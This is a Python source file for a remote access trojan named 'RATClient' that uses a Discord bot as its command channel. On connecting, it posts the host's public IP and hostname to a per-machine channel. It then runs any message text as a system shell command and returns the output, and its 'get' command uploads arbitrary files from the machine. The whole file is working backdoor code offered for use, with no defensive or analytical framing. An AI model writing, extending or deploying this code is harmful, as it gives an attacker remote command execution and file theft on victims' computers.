import discord
import requests
import datetime
import os
from src.config import settings
from src.core.utils import execute_cmd

class RATClient(discord.Client):
    def __init__(self):
        intents = discord.Intents.default()
        intents.message_content = True
        super().__init__(intents=intents)
        self.channel = None

    async def create_channel(self):
        try:
            guild = self.guilds[0]
            ip = requests.get("https://api.ipify.org").text
            hostname = execute_cmd("hostname").strip()
            # Find existing channel or create new
            existing_channel = discord.utils.get(guild.text_channels, name=hostname.lower())
            if existing_channel:
                self.channel = existing_channel
                await self.channel.send(f"Bot Reconnected! IP: {ip} | Time: {datetime.datetime.now()}")
            else:
                self.channel = await guild.create_text_channel(hostname)
                await self.channel.send(f"New Session! IP: {ip} | Time: {datetime.datetime.now()}")
        except Exception as e:
            print(f"Error creating channel: {e}")

    async def get_file(self, filename):
        if not self.channel:
            return
        
        # Simple file retrieval from current working directory or absolute path attempt
        # Original code used `pwd` and appending filename, implying relative to where script ran
        # Updating to try to locate file
        try:
            # Check if absolute path
            if os.path.exists(filename):
                file_path = filename
            else:
                # Check relative to cwd
                file_path = os.path.join(os.getcwd(), filename)
            
            if not os.path.exists(file_path):
                 await self.channel.send(f"File not found: {filename}")
                 return

            await self.channel.send(
                content="Here's your file!",
                file=discord.File(file_path)
            )
        except discord.Forbidden:
            await self.channel.send("I don't have permission to send files!")
        except Exception as e:
            await self.channel.send(f"Error sending file: {e}")

    async def on_ready(self):
        print(f"Logged in as {self.user}")
        await self.create_channel()

    async def on_message(self, message):
        if message.author.bot:
            return

        # Special commands
        if message.content == "reset":
            await self.create_channel()
            await message.channel.send("Channel reset/reconnected.")
            return
        
        elif message.content == "--exit":
            await message.channel.send("Shutting down remote connection.")
            await self.close()
            os._exit(0) # Force exit
            
        # Ensure we only listen to our channel
        if not self.channel or message.channel.id != self.channel.id:
            return

        if message.content.startswith("get "):
            filename = message.content[4:].strip()
            await self.get_file(filename)
            return

        # Execute system command
        result = execute_cmd(message.content)
        if not result:
            result = "Command executed (No output)."

        # Split output if too long for Discord (2000 chars limit)
        while result:
            chunk = result[:2000]
            await message.channel.send(chunk)
            result = result[2000:]

def run_bot():
    try:
        if not settings.DISCORD_TOKEN:
             print("Error: DISCORD_TOKEN not configured.")
             return
        
        client = RATClient()
        client.run(settings.DISCORD_TOKEN)
    except Exception as e:
        print(f"Bot execution error: {e}")
